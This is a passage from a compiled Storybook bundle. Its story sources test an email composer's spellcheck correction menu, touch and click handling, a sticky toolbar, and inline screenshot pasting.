}`,...C.parameters?.docs?.source},description:{story:"An answer against a revision the document has moved past paints nothing.",...C.parameters?.docs?.description}}};H.parameters={...H.parameters,docs:{...H.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Spellcheck suggestions",
  args: {
    initialHtml: \`<p>\${MISSPELT}</p>\`,
    lang: "en",
    spellcheck: slowSuggestions(600)
  },
  play: async ({
    canvasElement
  }) => {
    const editable = writingSurface(canvasElement);
    await waitFor(() => expect(spellMarks(editable).length).toBe(3), {
      timeout: 5000
    });
    clickOn(editable, "attachd");
    await waitFor(() => expect(spellNode(canvasElement, "[data-testid=spell-menu]")).toBeTruthy());
    await expect(menuRows(canvasElement, "spell-suggestion-skeleton")).toHaveLength(3);

    // What Hunspell offers over SCOWL, in its own order. The word the writer
    // meant is in it, which is the whole reason for a real dictionary.
    await waitFor(() => expect(menuRows(canvasElement, "spell-suggestion").map(row => row.textContent)).toEqual(["attach", "attached", "attache", "attach d"]), {
      timeout: 5000
    });
    const meant = menuRows(canvasElement, "spell-suggestion").find(row => row.textContent === "attached");
    if (!meant) throw new Error("no suggestion to pick");
    await userEvent.click(meant);
    await expect(editable.textContent).toBe(MISSPELT.replace("attachd", "attached"));
    await waitFor(() => expect(spellMarks(editable).length).toBe(2), {
      timeout: 5000
    });
    editable.focus();
    await userEvent.keyboard("{Control>}z{/Control}");
    await waitFor(() => expect(editable.textContent).toBe(MISSPELT), {
      timeout: 5000
    });
  }
}`,...H.parameters?.docs?.source},description:{story:`The correction menu over a marked word: up on the click with rows standing in
for suggestions that have not arrived, filled when they do, and one undo away
from the word that was there before.`,...H.parameters?.docs?.description}}};I.parameters={...I.parameters,docs:{...I.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Spellcheck menu at the right edge of a narrow editor",
  args: {
    initialHtml: \`<p>\${MISSPELT_MESSAGE}</p>\`,
    lang: "en",
    spellcheck: workerSpellcheck
  },
  decorators: [Story => <div data-testid="body-area" className="flex h-[260px] w-[320px] flex-col overflow-hidden rounded-md border border-line bg-canvas">
                <Story />
            </div>],
  play: async ({
    canvasElement
  }) => {
    const editable = writingSurface(canvasElement);
    const frame = canvasElement.querySelector<HTMLElement>("[data-testid=body-area]");
    if (!frame) throw new Error("the narrow frame is not mounted");
    await waitFor(() => expect(spellMarks(editable).length).toBeGreaterThan(0), {
      timeout: 5000
    });
    clickOn(editable, "confrm");
    const menu = await waitFor(() => {
      const found = spellNode(canvasElement, "[data-testid=spell-menu]");
      if (!found) throw new Error("the menu has not opened yet");
      return found;
    });

    // Portalled clear of the clipping ancestor rather than cut by it.
    await expect(frame.contains(menu)).toBe(false);
    const box = menu.getBoundingClientRect();
    await expect(box.left).toBeGreaterThanOrEqual(0);
    await expect(box.right).toBeLessThanOrEqual(window.innerWidth);
    await expect(spellNode(canvasElement, "[data-testid=spell-ignore]")?.textContent).toBe("Ignore for now");
  }
}`,...I.parameters?.docs?.source},description:{story:`A misspelt word at the right edge of a narrow, \`overflow-hidden\` editor —
the compose body's own shape (#731). The menu portals clear of that
ancestor rather than being clipped by it, and it stays inside the viewport
rather than running past the container's right edge and taking the page's
own scrollbar with it.`,...I.parameters?.docs?.description}}};M.parameters={...M.parameters,docs:{...M.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Spellcheck ignores a word for the session",
  args: {
    initialHtml: \`<p>\${MISSPELT}</p>\`,
    lang: "en",
    spellcheck: workerSpellcheck
  },
  play: async ({
    canvasElement
  }) => {
    const editable = writingSurface(canvasElement);
    await waitFor(() => expect(spellMarks(editable).length).toBe(3), {
      timeout: 5000
    });
    clickOn(editable, "attachd");
    const [ignore] = await waitFor(() => {
      const rows = menuRows(canvasElement, "spell-ignore");
      expect(rows).toHaveLength(1);
      return rows;
    });
    if (!ignore) throw new Error("the menu offers no way to ignore");
    await userEvent.click(ignore);
    await waitFor(() => expect(spellMarks(editable).length).toBe(2));

    // Typed onto the end rather than clicked into: a click on this surface is
    // now how the corrections open, and it would take the keyboard with it.
    editable.focus();
    caretToEnd(editable);
    await userEvent.keyboard(" Attachd again.");
    await waitFor(() => expect(spellMarks(editable).filter(range => {
      const text = range.startContainer.textContent ?? "";
      return text.slice(range.startOffset, range.endOffset).toLowerCase() === "attachd";
    })).toHaveLength(0), {
      timeout: 5000
    });
  }
}`,...M.parameters?.docs?.source},description:{story:`Ignoring a word takes its marks off for as long as the composer is open, and
later passes over the same text leave it alone. Nothing is written down: the
next composer marks it again.`,...M.parameters?.docs?.description}}};q.parameters={...q.parameters,docs:{...q.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Spellcheck opens on a click",
  args: {
    initialHtml: \`<p>\${MISSPELT}</p>\`,
    lang: "en",
    spellcheck: workerSpellcheck
  },
  play: async ({
    canvasElement
  }) => {
    const editable = writingSurface(canvasElement);
    const marked: [number, number][] = [[0, 3], [14, 18], [44, 51]];
    await waitFor(() => expect(spellMarkOffsets(editable)).toEqual(marked), {
      timeout: 5000
    });
    editable.focus();
    pressDownOn(editable, "redy");
    caretInto(editable, "redy");
    pressUpOn(editable, "redy");
    await waitFor(() => expect(spellNode(canvasElement, "[data-testid=spell-word]")?.textContent).toBe("redy"));
    // Long enough for the caret the click put down to have been read and
    // another checking pass to have gone by. It is still not what unmarks the
    // word: this is the writer looking at the corrections for it.
    await new Promise(rested => setTimeout(rested, 600));
    await expect(spellMarkOffsets(editable)).toEqual(marked);
    await userEvent.keyboard("{Escape}");
    await waitFor(() => expect(spellNode(canvasElement, "[data-testid=spell-menu]")).toBeNull());
    caretInto(editable, "redy");
    editable.dispatchEvent(new KeyboardEvent("keydown", {
      key: "ArrowLeft",
      bubbles: true
    }));
    await waitFor(() => expect(spellMarkOffsets(editable)).toEqual([[0, 3], [44, 51]]), {
      timeout: 5000
    });
  }
}`,...q.parameters?.docs?.source},description:{story:`A plain left click is what opens the corrections: a tablet has no right button
and nothing should be hidden behind one. The caret the click puts down is
reading rather than writing, so the squiggle it landed on stays where it is —
clicking a marked word must not be what unmarks it. The next key is the writer
back at the text, and the word under the caret goes quiet again.`,...q.parameters?.docs?.description}}};g.parameters={...g.parameters,docs:{...g.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Spellcheck corrections on a phone",
  globals: {
    viewport: {
      value: "mobile"
    }
  },
  args: {
    initialHtml: \`<p>\${MISSPELT}</p>\`,
    lang: "en",
    spellcheck: workerSpellcheck
  },
  decorators: [Story => <div data-testid="body-area" className="relative flex h-[560px] w-[360px] flex-col overflow-hidden rounded-md border border-line bg-canvas">
                <Story />
            </div>],
  play: async ({
    canvasElement
  }) => {
    const editable = writingSurface(canvasElement);
    await waitFor(() => expect(spellMarks(editable).length).toBe(3), {
      timeout: 5000
    });
    tapOn(editable, "redy");
    await waitFor(() => expect(spellNode(canvasElement, "[data-testid=spell-menu]")).toBeTruthy());
    await expect(spellNode(canvasElement, "[aria-label='Close corrections']")).toBeTruthy();
  }
}`,...g.parameters?.docs?.source},description:{story:`The same rows below the desktop gate: a tap in a marked word raises the sheet
rather than a popover under the thumb that opened it.`,...g.parameters?.docs?.description}}};L.parameters={...L.parameters,docs:{...L.parameters?.docs,source:{originalSource:`{
  ...SpellcheckOnTouch,
  tags: ["!dev"],
  name: "Spellcheck leaves a drag and the right button alone",
  play: async ({
    canvasElement
  }) => {
    const editable = writingSurface(canvasElement);
    await waitFor(() => expect(spellMarks(editable).length).toBe(3), {
      timeout: 5000
    });
    const menu = () => spellNode(canvasElement, "[data-testid=spell-menu]");
    pressOn(editable, "redy", {
      pointerType: "touch",
      travel: 40
    });
    await expect(menu()).toBeNull();
    pressOn(editable, "redy", {
      travel: 40
    });
    await expect(menu()).toBeNull();
    pressOn(editable, "redy", {
      button: 2
    });
    await expect(menu()).toBeNull();
    const contextMenu = new MouseEvent("contextmenu", {
      bubbles: true,
      cancelable: true,
      ...centreOf(markRect(editable, "redy"))
    });
    editable.dispatchEvent(contextMenu);
    await expect(contextMenu.defaultPrevented).toBe(false);
    await expect(menu()).toBeNull();
    tapOn(editable, "redy");
    await waitFor(() => expect(menu()).toBeTruthy());
    await userEvent.click(spellNode(canvasElement, "[aria-label='Close corrections']") as HTMLElement);
    await waitFor(() => expect(menu()).toBeNull());
    await waitFor(() => expect(document.activeElement).toBe(editable));
  }
}`,...L.parameters?.docs?.source},description:{story:`The other things a pointer does over a marked word: dragging out a selection
with either a finger or a mouse, and the right button, which belongs to the
browser's own menu. A sheet over the top of any of them is the one thing they
must not get. Closing the sheet hands the caret back.`,...L.parameters?.docs?.description}}};D.parameters={...D.parameters,docs:{...D.parameters?.docs,source:{originalSource:`{
  name: "Spellcheck playground",
  render: () => <SpellcheckWorkbench />
}`,...D.parameters?.docs?.source}}};j.parameters={...j.parameters,docs:{...j.parameters?.docs,source:{originalSource:`{
  name: "Spellcheck playground on a phone",
  globals: {
    viewport: {
      value: "mobile"
    }
  },
  render: () => <SpellcheckWorkbench />,
  decorators: [Story => <div data-testid="body-area" className="relative flex h-[640px] w-[360px] flex-col overflow-hidden rounded-md border border-line bg-canvas">
                <Story />
            </div>]
}`,...j.parameters?.docs?.source}}};A.parameters={...A.parameters,docs:{...A.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Toolbar over a scrolled body",
  args: {
    initialHtml: \`\${RICH_DOCUMENT}\${"<p>Another line of the message.</p>".repeat(30)}\`,
    lang: "nl",
    trailing: pinnedControls
  },
  play: async ({
    canvasElement
  }) => {
    const frame = canvasElement.querySelector<HTMLElement>("[data-testid=body-area]");
    const toggle = canvasElement.querySelector<HTMLElement>("[data-testid=compose-mode-toggle]");
    if (!frame || !toggle) throw new Error("the toolbar is not mounted");
    frame.scrollTop = 400;
    await expect(frame.scrollTop).toBeGreaterThan(0);
    await expect(toggle.getBoundingClientRect().top - frame.getBoundingClientRect().top).toBeLessThan(60);
  }
}`,...A.parameters?.docs?.source},description:{story:`The toolbar and the body share one scroller, so twenty lines of typing would
carry the toolbar off the top with them. It stays at the top of the body
while the text moves under it.`,...A.parameters?.docs?.description}}};F.parameters={...F.parameters,docs:{...F.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Pasting a screenshot inline",
  render: () => <InlineImageComposer />,
  play: async ({
    canvasElement
  }) => {
    const editable = canvasElement.querySelector<HTMLElement>("[data-testid=compose-body]");
    const outgoing = canvasElement.querySelector<HTMLElement>("[data-testid=outgoing-html]");
    if (!editable || !outgoing) throw new Error("the editor is not mounted");
    await userEvent.click(editable);
    await pasteScreenshot(editable);
    const image = await waitFor(() => {
      const shown = editable.querySelector("img");
      if (!shown) throw new Error("the screenshot is not in the body");
      return shown;
    });
    await expect(image).toHaveAttribute("alt", "chart.png");
    await waitFor(() => expect(image.naturalWidth).toBe(480));
    await waitFor(() => expect(outgoing.textContent).toContain('src="cid:chart.png@remit"'));
  }
}`,...F.parameters?.docs?.source}}};const tt=["Empty","RichContent","PasteResult","PastedImages","ClickBelowTheText","ToolbarInRich","NarrowToolbar","SpellcheckMarks","SpellcheckDutch","SpellcheckSlowDownload","SpellcheckDownloadFailed","SpellcheckWithoutDictionary","SpellcheckStaleAnswer","SpellcheckSuggestions","SpellcheckNearRightEdge","SpellcheckSessionIgnore","SpellcheckClickOpensCorrections","SpellcheckOnTouch","SpellcheckLeavesAPointerAlone","SpellcheckPlayground","SpellcheckPlaygroundOnTouch","StickyToolbar","PastedInlineImage"];export{f as ClickBelowTheText,R as Empty,v as NarrowToolbar,y as PasteResult,b as PastedImages,F as PastedInlineImage,P as RichContent,q as SpellcheckClickOpensCorrections,T as SpellcheckDownloadFailed,x as SpellcheckDutch,L as SpellcheckLeavesAPointerAlone,S as SpellcheckMarks,I as SpellcheckNearRightEdge,g as SpellcheckOnTouch,D as SpellcheckPlayground,j as SpellcheckPlaygroundOnTouch,M as SpellcheckSessionIgnore,E as SpellcheckSlowDownload,C as SpellcheckStaleAnswer,H as SpellcheckSuggestions,B as SpellcheckWithoutDictionary,A as StickyToolbar,k as ToolbarInRich,tt as __namedExportsOrder,et as default};
